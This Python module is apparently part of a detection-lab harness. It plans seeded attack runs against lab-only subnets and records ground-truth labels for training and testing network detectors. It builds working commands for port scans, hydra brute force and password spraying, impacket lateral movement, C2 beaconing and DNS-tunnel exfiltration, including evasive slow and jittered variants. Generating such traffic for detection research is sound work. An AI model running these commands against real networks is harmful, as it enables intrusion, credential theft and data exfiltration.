"""Attack runs for the PVE lab, including evasive variants and labels.

Each variant is a small, seeded plan that runs on a client container and
reaches only the lab LAN (``10.77.0.0/24``) or the WAN attacker container
(``10.88.0.0/24``). ``plan_attacks`` is pure so a day can be replayed from its
seed; ``run_attack`` executes one plan through the PVE host and returns the
ground-truth window with the actual measured start/end times.
"""

from __future__ import annotations

import ipaddress
import json
import math
import os
import random
import shlex
import subprocess
import time
from dataclasses import dataclass, replace
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

from ndr.contracts import GroundTruthRun
from ndr.labgen.benign import (
    CLIENT_NAMES,
    DAY_SECONDS,
    GUEST_BY_VMID,
    LAB_GUESTS,
    SMB_PASSWORD_ENV,
    SMB_USER,
    SSH_OPTIONS,
    SSH_PASSWORD_ENV,
    SSH_USER,
    SSH_WRONG_PASSWORD,
    LabGuest,
    executor_argv,
)

BUSINESS = (8 * 3600.0, 19 * 3600.0)
MIN_DURATION = 60.0
MAX_DURATION = 900.0
# Slow variants must clear their detector's emission gate in one run: D5 needs
# >= 8 connections per host pair and dns_guard needs 10 unique names per
# (source, domain) over 6 h, so a run carries 10 beacons / 20 queries.
BEACON_CONNECTIONS_PER_RUN = 10
DNS_QUERIES_PER_RUN = 20
SLOW_DURATION = 600.0
# Attack days are train days 1-2 (plain variants) and report days 6-7 (evasive
# variants); calibration days 3-5 carry no attacks. Two runs per variant per
# attack day give the 6 h entity enough contacts even when a slow run's
# jittered spacing lands near the gate.
RUNS_PER_ATTACK_DAY = 2
# The CT 201 listener runs under a guest-side timeout of planned end + 15 s and
# still needs launch time, so back-to-back same-port runs leave a real gap.
SERVER_GAP = 30.0
# masscan counts its retransmits against --rate (about two packets per unique
# port), so budget twice the port count inside 40% of the planned window.
MASSCAN_PORT_COUNT = 65535
MASSCAN_PACKET_FACTOR = 2
MASSCAN_BUDGET_FRACTION = 0.4
MASSCAN_MIN_RATE = 1000
MASSCAN_MAX_RATE = 10000
MASSCAN_WAIT_SEC = 1
# One hydra attempt against the local victim takes 3-4 s; 5 s bounds it.
HYDRA_ATTEMPT_OVERHEAD_SEC = 5.0
PORT_WAIT_ATTEMPTS = 12
PORT_WAIT_SEC = 5
PORT_BUSY_EXIT = 75
PROBE_FAILED_EXIT = 76
ABORT_EXITS = frozenset({PORT_BUSY_EXIT, PROBE_FAILED_EXIT})
SMB_DOMAIN = "LAB"

SIM_DIR = "/opt/ndr-sim"
BEACON = f"{SIM_DIR}/beacon.py"
DNS_EXFIL = f"{SIM_DIR}/dns_exfil.py"
C2_LISTENER = f"{SIM_DIR}/c2_listener.py"
DNS_SERVER = f"{SIM_DIR}/dns_server.py"
C2_PORT = 8080
C2_TLS_PORT = 8443
TLS_CERT = "/tmp/ndr-c2.crt"
TLS_KEY = "/tmp/ndr-c2.key"
DNS_DOMAIN = "exfil.lab"
TUNNEL_IP = "10.88.0.10"

WAN_ATTACKER = LAB_GUESTS["attacker"].address
LAN_VICTIM = LAB_GUESTS["victim"].address
LAN_SERVICE = LAB_GUESTS["service"].address
LAN_WINDOWS = LAB_GUESTS["windows"].address
CLIENT_IPS = tuple(LAB_GUESTS[name].address for name in CLIENT_NAMES)
HORIZONTAL_TARGETS = (
    LAN_VICTIM,
    *CLIENT_IPS,
    LAN_SERVICE,
    LAN_WINDOWS,
)

LAB_NETWORKS = (
    ipaddress.ip_network("10.77.0.0/24"),
    ipaddress.ip_network("10.88.0.0/24"),
)

SPLITS = ("train", "calibration", "report")
SPLIT_VALUES = frozenset({"train", "report"})
DEFAULT_SPLITS_PATH = Path("configs/lab-v3-splits.json")
ATTACK_ROOT = Path(
    os.environ.get("NDR_LAB_ATTACK_OUT", "data/lab-v3/attacks")
)

SCENARIOS: dict[str, tuple[str, tuple[str, ...], tuple[str, ...]]] = {
    "D2": ("port_scan", ("TA0007",), ("T1046",)),
    "D3": ("brute_force", ("TA0006",), ("T1110",)),
    "D5": ("c2_beaconing", ("TA0011",), ("T1071.001", "T1573")),
    "D6": ("lateral_movement", ("TA0008", "TA0002"), ("T1021.002", "T1569.002")),
    "D7": ("dns_tunneling", ("TA0010", "TA0011"), ("T1048", "T1071.004")),
}


@dataclass(frozen=True)
class Variant:
    """One attack technique and the parameters that keep it in the lab."""

    detector: str
    variant_id: str
    evasive: bool
    params: dict[str, Any]


def _variant(
    detector: str, variant_id: str, evasive: bool, **params: Any
) -> Variant:
    return Variant(detector, variant_id, evasive, params)


# Plain variants are the train split; evasive variants are held out for the
# report split (days 6-7) so they never drive a feature or threshold choice.
VARIANTS: dict[str, tuple[Variant, ...]] = {
    "D2": (
        _variant("D2", "nmap_fast", False),
        _variant("D2", "masscan", False),
        _variant("D2", "nmap_slow", True, timing="T1"),
        _variant("D2", "nmap_horizontal", True, timing="T2"),
    ),
    "D3": (
        _variant("D3", "hydra_ssh", False, attempts_per_min=60),
        _variant("D3", "hydra_ftp", False, attempts_per_min=60),
        _variant("D3", "spray", False, attempts_per_min=60),
        _variant(
            "D3", "hydra_slow", True, attempts_per_min=3, interval_sec=20
        ),
        _variant(
            "D3",
            "success_after_fail",
            True,
            attempts_per_min=3,
            interval_sec=20,
        ),
    ),
    "D5": (
        _variant("D5", "beacon_fast", False, interval_sec=10),
        _variant(
            "D5", "beacon_jitter", True, interval_sec=600, jitter=0.5
        ),
        _variant("D5", "beacon_https", True, interval_sec=900),
    ),
    "D6": (
        _variant("D6", "psexec", False),
        _variant("D6", "smbexec", False),
        _variant("D6", "wmiexec", False),
        _variant("D6", "atexec", False),
        _variant("D6", "smb_slow", True, delay_sec=120),
        _variant("D6", "smb_valid_account", True),
    ),
    "D7": (
        _variant("D7", "dns_fast", False, query_interval_sec=0.2),
        _variant(
            "D7",
            "dns_slow",
            True,
            query_interval_sec=30,
            label_length=24,
        ),
        _variant("D7", "iodine", False),
        _variant("D7", "dnscat2", False),
    ),
}


class LabRunAborted(RuntimeError):
    """The CT 201 listener could not start, so no label may be written."""


@dataclass(frozen=True)
class AttackRun:
    """One planned attack, addressed to lab-only endpoints."""

    detector: str
    variant_id: str
    evasive: bool
    attacker_ip: str
    victim_ip: str
    start_ts: float
    end_ts: float
    params: dict[str, Any]


def assert_lab_target(ip: str) -> None:
    """Reject any attack target outside the two lab bridges."""

    try:
        address = ipaddress.ip_address(ip)
    except ValueError as exc:
        raise ValueError(f"not an IP address: {ip!r}") from exc
    if not any(address in network for network in LAB_NETWORKS):
        raise ValueError(f"attack target is outside the lab: {ip!r}")


VARIANT_IDS = frozenset(
    variant.variant_id
    for variants in VARIANTS.values()
    for variant in variants
)


def load_variant_splits(path: Path = DEFAULT_SPLITS_PATH) -> dict[str, str]:
    """Load ``variant_id -> "train"|"report"`` from the split file.

    The file is authoritative (Task 16 writes it before collection). It must
    map every registry variant exactly once; a missing file, unknown variant,
    missing variant or bad split value raises ``ValueError`` so a half-written
    split can never silently change which runs are collected.
    """

    path = Path(path)
    try:
        payload = json.loads(path.read_text(encoding="utf-8"))
    except FileNotFoundError:
        raise ValueError(f"lab-v3 split file not found: {path}") from None
    except json.JSONDecodeError as exc:
        raise ValueError(f"{path}: invalid JSON: {exc.msg}") from exc
    variants = payload.get("variants") if isinstance(payload, dict) else None
    if not isinstance(variants, dict):
        raise ValueError(f"{path}: expected an object with a 'variants' object")
    unknown = sorted(set(variants) - VARIANT_IDS)
    missing = sorted(VARIANT_IDS - set(variants))
    if unknown:
        raise ValueError(f"{path}: unknown variants: {', '.join(unknown)}")
    if missing:
        raise ValueError(f"{path}: missing variants: {', '.join(missing)}")
    splits: dict[str, str] = {}
    for variant_id, split in variants.items():
        if not isinstance(split, str) or split not in SPLIT_VALUES:
            raise ValueError(f"{path}: {variant_id}: invalid split {split!r}")
        splits[str(variant_id)] = split
    return splits


def _server_port(run: AttackRun) -> int | None:
    """CT 201 port a run binds, so runs that share it cannot overlap."""

    if run.detector == "D5":
        return C2_TLS_PORT if run.variant_id == "beacon_https" else C2_PORT
    if run.detector == "D7":
        return 53
    return None


def _schedule_day(
    runs: list[AttackRun], day_start: float, seed: int
) -> list[AttackRun]:
    """Lay every run on one non-overlapping timeline inside working hours.

    The runner executes a day sequentially, so overlap makes later runs start
    late and be skipped once they are more than 15 minutes past their planned
    start. Runs are packed end to end from a seeded start; a same-port
    neighbour keeps the 30 s listener gap. A day whose load does not fit the
    08:00-19:00 window raises instead of silently dropping runs.
    """

    order = sorted(
        runs, key=lambda run: (run.start_ts, run.detector, run.variant_id)
    )
    window = BUSINESS[1] - BUSINESS[0]
    gaps = sum(
        SERVER_GAP
        for left, right in zip(order, order[1:])
        if _server_port(left) is not None
        and _server_port(left) == _server_port(right)
    )
    total = sum(run.end_ts - run.start_ts for run in order) + gaps
    if total > window:
        raise ValueError(
            f"{len(order)} runs need {total:.0f}s but the working window is "
            f"{window:.0f}s"
        )
    rng = random.Random(f"{seed}:{day_start!r}:schedule")
    cursor = day_start + BUSINESS[0] + rng.uniform(0.0, window - total)
    scheduled: list[AttackRun] = []
    for index, run in enumerate(order):
        duration = run.end_ts - run.start_ts
        scheduled.append(
            replace(run, start_ts=cursor, end_ts=cursor + duration)
        )
        cursor += duration
        if index + 1 < len(order):
            port = _server_port(run)
            if port is not None and port == _server_port(order[index + 1]):
                cursor += SERVER_GAP
    return scheduled


def _run_rng(
    seed: int, day_start: float, variant_id: str, run_index: int
) -> random.Random:
    """Seed one run from (day, variant, run index).

    Days differ even with the same ``--seed``; replaying the same day with the
    same seed reproduces every run exactly.
    """

    return random.Random(f"{seed}:{day_start!r}:{variant_id}:{run_index}")


def _variant_duration(variant: Variant, rng: random.Random) -> float:
    """Duration for one run; slow variants last long enough for the guard.

    Plain variants keep the 60-900 s spread. ``beacon_jitter`` and
    ``beacon_https`` run ``max(600, interval * 10)`` s (6000 s and 9000 s) so
    one run yields ten beacons, and ``dns_slow`` runs
    ``max(600, query_interval * 20)`` s so ten unique names clear dns_guard.
    """

    if variant.variant_id in {"beacon_jitter", "beacon_https"}:
        interval = float(variant.params["interval_sec"])
        return float(max(SLOW_DURATION, interval * BEACON_CONNECTIONS_PER_RUN))
    if variant.variant_id == "dns_slow":
        interval = float(variant.params["query_interval_sec"])
        return float(max(SLOW_DURATION, interval * DNS_QUERIES_PER_RUN))
    return round(rng.uniform(MIN_DURATION, MAX_DURATION), 3)


def plan_attacks(*, split: str, day_start: float, seed: int) -> list[AttackRun]:
    """Plan one seeded day of attacks for ``split``.

    The variant-to-split assignment comes from ``configs/lab-v3-splits.json``
    (``load_variant_splits``); calibration days carry no attacks. Each variant
    runs twice so the day's traffic is not a single sample, slow evasive
    variants get a duration long enough for their emission gate, and the whole
    day is laid out as one non-overlapping timeline inside working hours so
    the sequential runner never skips a run.
    """

    if split not in SPLITS:
        raise ValueError(f"unknown attack split: {split!r}")
    if split == "calibration":
        return []

    splits = load_variant_splits(DEFAULT_SPLITS_PATH)
    runs: list[AttackRun] = []
    for detector, variants in VARIANTS.items():
        for variant in variants:
            if splits[variant.variant_id] != split:
                continue
            for run_index in range(RUNS_PER_ATTACK_DAY):
                rng = _run_rng(seed, day_start, variant.variant_id, run_index)
                duration = _variant_duration(variant, rng)
                start_offset = round(rng.uniform(*BUSINESS), 3)
                start_offset = min(start_offset, DAY_SECONDS - duration)
                client = rng.choice(CLIENT_NAMES)
                attacker = LAB_GUESTS[client]
                if detector == "D5":
                    victim_ip = WAN_ATTACKER
                elif detector == "D7":
                    victim_ip = LAN_SERVICE
                elif detector == "D6":
                    victim_ip = LAN_WINDOWS
                else:
                    victim_ip = LAN_VICTIM
                runs.append(
                    AttackRun(
                        detector=detector,
                        variant_id=variant.variant_id,
                        evasive=variant.evasive,
                        attacker_ip=attacker.address,
                        victim_ip=victim_ip,
                        start_ts=day_start + start_offset,
                        end_ts=day_start + start_offset + duration,
                        params={
                            **variant.params,
                            "guest": attacker.vmid,
                            "client": client,
                            "duration": duration,
                        },
                    )
                )
    return _schedule_day(runs, day_start, seed)


def _source_guest(run: AttackRun) -> LabGuest:
    vmid = run.params.get("guest")
    if not isinstance(vmid, int) or isinstance(vmid, bool) or vmid not in GUEST_BY_VMID:
        raise ValueError(f"unknown guest vmid in attack params: {vmid!r}")
    return GUEST_BY_VMID[vmid]


def _number(value: float) -> str:
    return str(int(value)) if float(value).is_integer() else repr(float(value))


def _require_env(name: str) -> str:
    return f': "${{{name}:?}}"'


def _guest_timeout(run: AttackRun) -> float:
    # Includes the bounded port-free wait before a CT 201 listener starts.
    return run.end_ts - run.start_ts + 90.0


# --- command builders -------------------------------------------------------


def _masscan_rate(duration: float) -> int:
    budget = max(1.0, duration * MASSCAN_BUDGET_FRACTION)
    rate = math.ceil(
        MASSCAN_PORT_COUNT * MASSCAN_PACKET_FACTOR / budget
    )
    return max(MASSCAN_MIN_RATE, min(MASSCAN_MAX_RATE, rate))


def _scan_command(run: AttackRun) -> list[str]:
    timing = str(run.params.get("timing", "T4"))
    match run.variant_id:
        case "nmap_fast":
            return [
                "nmap",
                "-sS",
                "-Pn",
                "-T4",
                "--top-ports",
                "1000",
                LAN_VICTIM,
            ]
        case "masscan":
            duration = float(run.params.get("duration", MIN_DURATION))
            return [
                "masscan",
                "-p1-65535",
                "--rate",
                str(_masscan_rate(duration)),
                "--wait",
                str(MASSCAN_WAIT_SEC),
                LAN_VICTIM,
            ]
        case "nmap_slow":
            return [
                "nmap",
                "-sS",
                "-Pn",
                f"-{timing}",
                "--max-retries",
                "1",
                "--top-ports",
                "100",
                LAN_VICTIM,
            ]
        case "nmap_horizontal":
            return [
                "nmap",
                "-sS",
                "-Pn",
                f"-{timing}",
                "-p",
                "445",
                *HORIZONTAL_TARGETS,
            ]
        case _:
            raise ValueError(f"unknown D2 variant: {run.variant_id!r}")


def _hydra_password_file() -> list[str]:
    return [
        'pw=$(mktemp)',
        "trap 'rm -f \"$pw\"' EXIT",
        "seq 1 60 | sed 's/^/lab-wrong-/' > \"$pw\"",
    ]


def _brute_command(run: AttackRun) -> list[str]:
    interval = float(run.params.get("interval_sec", 1.0))
    duration = float(run.params.get("duration", MIN_DURATION))
    attempts = max(1, int(duration / interval))
    match run.variant_id:
        case "hydra_ssh" | "hydra_ftp":
            service = "ssh" if run.variant_id == "hydra_ssh" else "ftp"
            lines = _hydra_password_file()
            lines.append(
                f'hydra -I -l {SSH_USER} -P "$pw" -t 2 -f '
                f"{service}://{LAN_VICTIM}"
            )
            return ["sh", "-c", "\n".join(lines)]
        case "spray":
            lines = [
                "uf=$(mktemp)",
                "trap 'rm -f \"$uf\"' EXIT",
                "printf '%s\\n' admin labadmin root operator test > \"$uf\"",
                f"hydra -I -L \"$uf\" -p {SSH_WRONG_PASSWORD} -t 2 -f "
                f"ssh://{LAN_VICTIM}",
            ]
            return ["sh", "-c", "\n".join(lines)]
        case "hydra_slow":
            lines = [
                f"for i in $(seq 1 {attempts}); do",
                f"  hydra -I -l {SSH_USER} -p \"lab-wrong-$i\" -t 1 -f "
                f"ssh://{LAN_VICTIM}",
                f"  sleep {_number(interval)}",
                "done",
            ]
            return ["sh", "-c", "\n".join(lines)]
        case "success_after_fail":
            sleep_sec = max(1.0, interval - HYDRA_ATTEMPT_OVERHEAD_SEC)
            lines = [_require_env(SSH_PASSWORD_ENV)]
            for attempt in range(attempts):
                lines.append(
                    f'hydra -I -l {SSH_USER} -p "lab-wrong-{attempt}" -t 1 -f '
                    f"ssh://{LAN_VICTIM} || true"
                )
                if attempt < attempts - 1:
                    lines.append(f"sleep {_number(sleep_sec)}")
            lines.append(
                f'sshpass -p "${SSH_PASSWORD_ENV}" ssh {SSH_OPTIONS} '
                f"{SSH_USER}@{LAN_VICTIM} true"
            )
            return ["sh", "-c", "\n".join(lines)]
        case _:
            raise ValueError(f"unknown D3 variant: {run.variant_id!r}")


def _impacket_script(tool: str, duration: float) -> list[str]:
    target = f'"LAB/{SMB_USER}:${{{SMB_PASSWORD_ENV}}}@{LAN_WINDOWS}"'
    if tool == "smbexec":
        # smbexec is an interactive shell with no command positional; feed one
        # command plus exit on stdin and let it return non-zero on failure.
        return [
            _require_env(SMB_PASSWORD_ENV),
            f"printf 'cmd.exe /c whoami\\nexit\\n' | "
            f"timeout {int(duration)}s impacket-smbexec {target}",
        ]
    return [
        _require_env(SMB_PASSWORD_ENV),
        f"timeout {int(duration)}s impacket-{tool} {target} "
        '"cmd.exe /c whoami"',
    ]


def _lateral_command(run: AttackRun) -> list[str]:
    duration = float(run.params.get("duration", MIN_DURATION))
    match run.variant_id:
        case "psexec" | "smbexec" | "wmiexec" | "atexec":
            return ["sh", "-c", "\n".join(_impacket_script(run.variant_id, duration))]
        case "smb_slow":
            delay = float(run.params.get("delay_sec", 120))
            steps = max(1, int(duration / delay))
            lines = [_require_env(SMB_PASSWORD_ENV)]
            lines.append(f"for i in $(seq 1 {steps}); do")
            lines.append(
                f'  timeout {int(delay)}s impacket-atexec '
                f'"LAB/{SMB_USER}:${{{SMB_PASSWORD_ENV}}}@{LAN_WINDOWS}" '
                '"cmd.exe /c whoami" || true'
            )
            lines.append(f"  sleep {_number(delay)}")
            lines.append("done")
            return ["sh", "-c", "\n".join(lines)]
        case "smb_valid_account":
            steps = max(1, int(duration / 20))
            lines = [_require_env(SMB_PASSWORD_ENV)]
            lines.append(f"for i in $(seq 1 {steps}); do")
            lines.append(
                f'  smbclient //{LAN_WINDOWS}/share '
                f'-U "LAB\\\\{SMB_USER}%${{{SMB_PASSWORD_ENV}}}" '
                '-c "ls" || true'
            )
            lines.append("  sleep 20")
            lines.append("done")
            return ["sh", "-c", "\n".join(lines)]
        case _:
            raise ValueError(f"unknown D6 variant: {run.variant_id!r}")


def _lan_command(run: AttackRun) -> list[str]:
    match run.detector:
        case "D2":
            return _scan_command(run)
        case "D3":
            return _brute_command(run)
        case "D6":
            return _lateral_command(run)
        case _:
            raise ValueError(f"unsupported LAN detector: {run.detector!r}")


def _beacon_command(run: AttackRun) -> list[str]:
    interval = float(run.params["interval_sec"])
    jitter = float(run.params.get("jitter", 0.0)) * interval
    https = run.variant_id == "beacon_https"
    return [
        "python3",
        BEACON,
        "--target",
        WAN_ATTACKER,
        "--port",
        str(C2_TLS_PORT if https else C2_PORT),
        "--interval",
        _number(interval),
        "--jitter",
        _number(jitter),
        "--duration",
        str(int(float(run.params["duration"]))),
        *(["--scheme", "https"] if https else []),
    ]


def _c2_server_command(run: AttackRun) -> tuple[list[str] | None, list[str]]:
    """Return the optional TLS setup argv and the bare listener argv."""

    if run.variant_id != "beacon_https":
        return None, [
            "python3",
            C2_LISTENER,
            "--port",
            str(C2_PORT),
        ]
    setup = [
        "sh",
        "-c",
        f"[ -s {TLS_CERT} ] || openssl req -x509 -newkey rsa:2048 -nodes "
        f"-subj /CN={WAN_ATTACKER} -keyout {TLS_KEY} -out {TLS_CERT} "
        "-days 2 >/dev/null 2>&1",
    ]
    return setup, [
        "python3",
        C2_LISTENER,
        "--port",
        str(C2_TLS_PORT),
        "--tls-cert",
        TLS_CERT,
        "--tls-key",
        TLS_KEY,
    ]


def _dns_exfil_command(run: AttackRun) -> list[str]:
    interval = float(run.params["query_interval_sec"])
    label = int(run.params.get("label_length", 50))
    duration = float(run.params["duration"])
    rate = 1.0 / interval
    size = max(1, min(65536, round(duration / interval) * label * 5 // 8))
    return [
        "python3",
        DNS_EXFIL,
        "--server",
        LAN_SERVICE,
        "--domain",
        DNS_DOMAIN,
        "--rate",
        repr(rate),
        "--size",
        str(size),
        "--label",
        str(label),
    ]


def _tunnel_server_command(run: AttackRun) -> tuple[list[str] | None, list[str]]:
    """Return the optional setup argv and the bare CT 201 server argv.

    ``_execute_tunnel`` adds the single guest-side timeout; keeping it here
    out would produce ``timeout timeout`` for the D7 servers.
    """

    match run.variant_id:
        case "beacon_fast" | "beacon_jitter" | "beacon_https":
            return _c2_server_command(run)
        case "dns_fast" | "dns_slow":
            return None, [
                "python3",
                DNS_SERVER,
                "--port",
                "53",
                "--zone",
                DNS_DOMAIN,
            ]
        case "iodine":
            return None, [
                "iodined",
                "-f",
                "-n",
                WAN_ATTACKER,
                TUNNEL_IP,
                DNS_DOMAIN,
            ]
        case "dnscat2":
            # The Ruby server exits on stdin EOF (which systemd gives the
            # runner), so keep its console input open for the whole timeout.
            return None, [
                "sh",
                "-c",
                f"tail -f /dev/null | exec dnscat2-server {DNS_DOMAIN}",
            ]
        case _:
            raise ValueError(f"unknown D7 variant: {run.variant_id!r}")


def _tunnel_client_command(run: AttackRun) -> list[str]:
    match run.variant_id:
        case "beacon_fast" | "beacon_jitter" | "beacon_https":
            return _beacon_command(run)
        case "dns_fast" | "dns_slow":
            return _dns_exfil_command(run)
        case "iodine":
            return ["iodine", "-f", "-r", LAN_SERVICE, DNS_DOMAIN]
        case "dnscat2":
            # domain= belongs in the single --dns option; passing it as a
            # positional argument is rejected by dnscat2 v0.07.
            return [
                "dnscat2",
                "--dns",
                f"server={LAN_SERVICE},port=53,domain={DNS_DOMAIN}",
            ]
        case _:
            raise ValueError(f"unknown D7 variant: {run.variant_id!r}")


# --- execution --------------------------------------------------------------


def _run(
    argv: list[str], log_path: Path, *, timeout: float
) -> int:
    log_path.parent.mkdir(parents=True, exist_ok=True)
    try:
        with log_path.open("wb") as log:
            completed = subprocess.run(
                argv,
                check=False,
                stdout=log,
                stderr=subprocess.STDOUT,
                timeout=timeout,
            )
    except subprocess.TimeoutExpired:
        return 124
    return int(completed.returncode)


def _execute_tunnel(run: AttackRun, out: Path) -> int:
    client = _source_guest(run)
    server = LAB_GUESTS["attacker"]
    timeout = _guest_timeout(run)
    duration = int(float(run.params["duration"]))
    setup_command, server_command = _tunnel_server_command(run)
    server_argv = executor_argv(
        server,
        ["timeout", f"{duration + 15}s", *server_command],
        timeout=timeout,
    )
    client_argv = executor_argv(
        client,
        ["timeout", f"{duration + 5}s", *_tunnel_client_command(run)],
        timeout=timeout,
    )
    port = _server_port(run)
    probe = shlex.join(executor_argv(server, ["ss", "-ltnu"], timeout=timeout))
    lines: list[str] = []
    if setup_command is not None:
        lines.append(
            shlex.join(executor_argv(server, setup_command, timeout=timeout))
        )
    lines.extend(
        [
            "ready=0",
            f"for _ in $(seq 1 {PORT_WAIT_ATTEMPTS}); do",
            f"  probe_out=$({probe})",
            "  probe_rc=$?",
            '  if [ "$probe_rc" -ne 0 ]; then',
            f'    echo "CT 201 port {port} probe failed (rc=$probe_rc)" >&2',
            f"    exit {PROBE_FAILED_EXIT}",
            "  fi",
            "  if ! printf '%s\\n' \"$probe_out\" | "
            f"grep -qE '[:.]{port}[[:space:]]'; then",
            "    ready=1; break",
            "  fi",
            f"  sleep {PORT_WAIT_SEC}",
            "done",
            'if [ "$ready" -ne 1 ]; then',
            f'  echo "CT 201 port {port} stayed busy for '
            f'{PORT_WAIT_ATTEMPTS * PORT_WAIT_SEC}s" >&2',
            f"  exit {PORT_BUSY_EXIT}",
            "fi",
            'echo "NDR_ATTACK_START $(date +%s.%N)"',
            f"{shlex.join(server_argv)} > {shlex.quote(str(out / 'server.log'))} "
            "2>&1 &",
            "server_pid=$!",
            "sleep 2",
            f"{shlex.join(client_argv)} > "
            f"{shlex.quote(str(out / 'implant.log'))} 2>&1",
            "rc=$?",
            'kill "$server_pid" 2>/dev/null || true',
            'wait "$server_pid" 2>/dev/null || true',
            "exit $rc",
        ]
    )
    return _run(["sh", "-c", "\n".join(lines)], out / "runner.log", timeout=timeout)


def _execute(run: AttackRun, out: Path) -> int:
    """Run one attack and return its exit code; output goes under ``out``."""

    if run.detector in {"D5", "D7"}:
        return _execute_tunnel(run, out)
    guest = _source_guest(run)
    duration = int(float(run.params["duration"]))
    argv = executor_argv(
        guest,
        ["timeout", f"{duration + 5}s", *_lan_command(run)],
        timeout=_guest_timeout(run),
    )
    return _run(argv, out / "attack.log", timeout=_guest_timeout(run))


def _run_dir(run_id: str) -> Path:
    return Path(ATTACK_ROOT) / run_id


def _attack_start_marker(out: Path) -> float | None:
    """Return the ``NDR_ATTACK_START`` epoch the tunnel script printed."""

    try:
        text = (out / "runner.log").read_text(encoding="utf-8", errors="replace")
    except OSError:
        return None
    for line in text.splitlines():
        if line.startswith("NDR_ATTACK_START "):
            try:
                return float(line.split(None, 1)[1])
            except ValueError:
                return None
    return None


def _utc(timestamp: float) -> datetime:
    return datetime.fromtimestamp(timestamp, UTC)


def run_attack(run: AttackRun, *, dry_run: bool = False) -> GroundTruthRun:
    """Execute (or dry-run) one planned attack and return its label.

    Both endpoints are validated before anything runs. A real run records the
    measured wall-clock window; a dry run keeps the planned window and writes
    nothing.
    """

    assert_lab_target(run.attacker_ip)
    assert_lab_target(run.victim_ip)
    run_id = f"lab-{run.detector.lower()}-{run.variant_id}-{int(run.start_ts)}"
    scenario, tactics, techniques = SCENARIOS[run.detector]

    if dry_run:
        start_ts, end_ts = run.start_ts, run.end_ts
        exit_code: int | None = None
    else:
        out = _run_dir(run_id)
        out.mkdir(parents=True, exist_ok=True)
        started = time.time()
        exit_code = _execute(run, out)
        if exit_code in ABORT_EXITS:
            raise LabRunAborted(
                f"{run.detector}/{run.variant_id}: CT 201 listener did not "
                f"start (exit {exit_code}); see {out / 'runner.log'}"
            )
        ended = time.time()
        marker = _attack_start_marker(out)
        start_ts = marker if marker is not None else started
        end_ts = max(ended, start_ts + 0.000_001)

    notes = f"evasive={'true' if run.evasive else 'false'}"
    if exit_code is not None:
        notes = f"{notes}; exit_code={exit_code}"

    ground_truth = GroundTruthRun(
        run_id=run_id,
        scenario=scenario,
        kind="attack",
        variant=run.variant_id,
        start_ts=_utc(start_ts),
        end_ts=_utc(end_ts),
        attacker_ip=run.attacker_ip,
        victim_ip=run.victim_ip,
        tool="labgen",
        source="lab-v3",
        mitre_tactic=list(tactics),
        mitre_technique=list(techniques),
        expected_detection=[run.detector],
        notes=notes,
        environment="pve",
        cv_group=run.detector,
    )
    if not dry_run:
        (out / "run.json").write_text(
            ground_truth.model_dump_json(indent=2) + "\n", encoding="utf-8"
        )
    return ground_truth
